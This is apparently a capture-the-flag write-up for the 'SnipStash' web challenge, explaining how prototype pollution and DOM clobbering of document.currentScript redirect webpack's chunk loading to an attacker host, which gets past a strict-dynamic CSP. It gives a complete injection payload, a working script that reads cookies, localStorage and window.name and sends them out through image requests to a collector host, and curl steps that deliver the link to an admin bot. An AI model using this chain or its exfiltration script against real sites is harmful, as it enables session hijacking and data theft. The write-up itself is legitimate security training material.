# SnipStash

## Summary

flag sits in the admin bot's localStorage on the app origin, js on that origin under `script-src 'nonce-...' 'strict-dynamic'` is what it takes. the server drops the ?note html in the page before the two nonced scripts, an `<input name="__proto__[widgets][enabled]">` pollutes Object.prototype through the bundle's form to object helper and the app goes to load a webpack chunk, an `<img name="currentScript">` clobbers document.currentScript and webpack takes my host as publicPath. the nonced bundle creates the chunk, strict-dynamic runs it

## Code analysis

black box, first the headers of the page

```http
HTTP/1.1 200 OK
Content-Type: text/html
Content-Security-Policy: default-src 'none'; script-src 'nonce-diS9O8AnGCfTCQlgWuHM5A==' 'strict-dynamic'; style-src 'unsafe-inline'; img-src *; connect-src 'self'; base-uri 'none'
```

inline handlers and my own `<script>` are dead. img-src * though, any image goes out, that's the exit for the data once js runs. and strict-dynamic trusts every script a nonced script creates, which means the bundle has to create one for me, with a src i pick

who renders the preview? not the client, /assets/report.js just copies ?note in the textarea and posts the url to /report. the server fills it, and its filter only goes after the `on*=` attributes, a test note comes back like this

```html
<div id="preview"><b>hi</b><input name="a[b]" value=1><img src=x data-x=alert(1)><form id=z></form></div>
```

name, id, input, form, everything stays, and it lands in the body before the two `<script nonce>`, that order comes back later

654 KB of /assets/app.bundle.js, DOMPurify 3.2.3 in front (bundled, never called), then jQuery and the app, obfuscated with an rc4 string array. webcrack (2.16.0) undoes all of it

```js
import { webcrack } from 'webcrack'
import fs from 'fs'

const [src, dst] = process.argv.slice(2)
const r = await webcrack(fs.readFileSync(src, 'utf8'), { jsx: false })
fs.writeFileSync(dst, r.code)
if (r.bundle) await r.save(dst + '.d')
console.log('done', r.code.length, !!r.bundle)
```

```bash
~ ❯ node crack.mjs app.bundle.js out.js
done 341529 true
```

end of out.js, that's where the app sits (out.js:8055-8073). every `input[name]` of the document goes through a path setter, name split on `[`, nothing checks the keys

```js
function _0x5e3fc0(_0x4d299c, _0x26a3de, _0x5684dd) {
  var _0x3d176a = _0x26a3de.replace(/\]/g, "").split("[");
  var _0xd8180e = _0x4d299c;
  for (var _0x2d6ddb = 0; _0x2d6ddb < _0x3d176a.length - 1; _0x2d6ddb++) {
    var _0xeebbf8 = _0x3d176a[_0x2d6ddb];
    if (_0xd8180e[_0xeebbf8] == null || typeof _0xd8180e[_0xeebbf8] !== "object") {
      _0xd8180e[_0xeebbf8] = {};
    }
    _0xd8180e = _0xd8180e[_0xeebbf8];
  }
  _0xd8180e[_0x3d176a[_0x3d176a.length - 1]] = _0x5684dd;
}
function _0x2f4ac8() {
  var _0x2cdc45 = {};
  var _0xc91777 = document.querySelectorAll("input[name]");
  for (var _0x4bb939 = 0; _0x4bb939 < _0xc91777.length; _0x4bb939++) {
    _0x5e3fc0(_0x2cdc45, _0xc91777[_0x4bb939].name, _0xc91777[_0x4bb939].value);
  }
  return _0x2cdc45;
}
```

`__proto__[widgets][enabled]` splits into `["__proto__","widgets","enabled"]`. `obj["__proto__"]` is Object.prototype, an object, the loop walks right in and writes `Object.prototype.widgets = {enabled: "1"}`

right after that, a property read on a brand new empty object (out.js:8075-8093)

```js
function _0x4136f5() {
  _0x2f4ac8();
  var _0x4d055e = {};
  var _0x4dd456 = _0x4d055e.widgets;
  if (_0x4dd456 && _0x4dd456.enabled) {
    var _0x2a37b7 = document.getElementById("widgets");
    _0x47cdc1(_0x2a37b7).attr(_0x4dd456);
    _0x47cdc1.ajax({
      url: "/widgets.json",
      dataType: "json"
    }).done(function (_0x7ac7b0) {
      _0x4d6fd8.e(303).then(_0x4d6fd8.t.bind(_0x4d6fd8, 315, 19)).then(function (_0x5a955f) {
        if (_0x5a955f && _0x5a955f.render) {
          _0x5a955f.render(_0x2a37b7, _0x7ac7b0);
        }
      }).catch(function () {});
    });
  }
}
```

`{}.widgets` can only come from the prototype, nothing in the page sets it. this branch waits for the pollution, and the empty `<div id="widgets">` at the top of the page is its target

`_0x4d6fd8.e(303)` is `__webpack_require__.e`, it loads `__webpack_require__.p + "widget.chunk.js"` with a `document.createElement("script")` stuck in the head (out.js:7872-7874, 7895-7951, 7999). the legit chunk does nothing bad, `render` writes "Widgets ready" in textContent, and /widgets.json is fixed json too, `?callback=` changes nothing, no jsonp to grab. where does `.p` come from then? (out.js:7966-7985)

```js
var _0x335444 = _0x4d6fd8.g.document;
if (!_0x5140cf && _0x335444) {
  if (_0x335444.currentScript) {
    _0x5140cf = _0x335444.currentScript.src;
  }
  ...
}
_0x5140cf = _0x5140cf.replace(/#.*$/, "").replace(/\?.*$/, "").replace(/\/[^\/]+$/, "/");
_0x4d6fd8.p = _0x5140cf;
```

webpack's automatic publicPath, computed once when the bundle runs. named properties on document win over its builtins, an `<img name="currentScript">` already in the dom at that moment beats the native getter. and mine is there in time, the server put my note before the `<script>` tags. `src="https://<collector>/x/y"` and p turns into `https://<collector>/x/`

![server rendered note before the nonced bundle](img/snipstash/screen1.png)

## Exploitation

whole note, two tags

```html
<input name="__proto__[widgets][enabled]" value="1"><img name="currentScript" src="https://<collector>/x/y">
```

1. bundle runs, webpack takes `img.src` as publicPath
2. at DOMContentLoaded the path setter pollutes Object.prototype.widgets
3. `{}.widgets.enabled` is "1", $.ajax /widgets.json, then `__webpack_require__.e(303)`
4. `<script src="https://<collector>/x/widget.chunk.js">` is created by the nonced bundle, strict-dynamic lets it run on the origin of the app

![chunk from my host running on the app origin](img/snipstash/screen2.png)

what does the chunk take from the bot? cookie, localStorage and window.name, all of it out in img urls. my first try fired all the images at once and half the hits never showed up. second version goes one image after the other and keeps a reference on each

```js
(function(){
var C='https://<collector>/c?';var q=[];var keep=window.__k=[];var n=0;
function s(k,v){v=String(v);var i=0;do{q.push(C+'k='+k+'&n='+(n++)+'&i='+i+'&d='+encodeURIComponent(v.slice(i,i+1200)));i+=1200}while(i<v.length);pump()}
var busy=false;function pump(){if(busy||!q.length)return;busy=true;var im=new Image();keep.push(im);im.onload=im.onerror=function(){busy=false;pump()};im.src=q.shift()}
s('ck',document.cookie);s('ls',JSON.stringify(localStorage));s('wn',window.name);s('loc',location.href);
})();
```

## Steps to reproduce

1. chunk above served at `https://<collector>/x/widget.chunk.js` (content-type text/javascript)

2. note comes back untouched

```bash
~ ❯ curl -s -G --data-urlencode 'note=<input name="__proto__[widgets][enabled]" value="1"><img name="currentScript" src="https://<collector>/x/y">' http://136.71.2.216:6017/ | grep 'id="preview"'
    <div id="preview"><input name="__proto__[widgets][enabled]" value="1"><img name="currentScript" src="https://<collector>/x/y"></div>
```

3. url to the admin

```bash
~ ❯ curl -s http://136.71.2.216:6017/report -H 'Content-Type: application/json' -d '{"url":"http://136.71.2.216:6017/?note=%3Cinput%20name%3D%22__proto__%5Bwidgets%5D%5Benabled%5D%22%20value%3D%221%22%3E%3Cimg%20name%3D%22currentScript%22%20src%3D%22https%3A%2F%2F<collector>%2Fx%2Fy%22%3E"}'
visiting shortly
```

4. a second later the bot pulls /x/widget.chunk.js, and the `k=ls` hit carries `{"flag":"flag{...}"}`

![collector hits from the bot](img/snipstash/screen3.png)
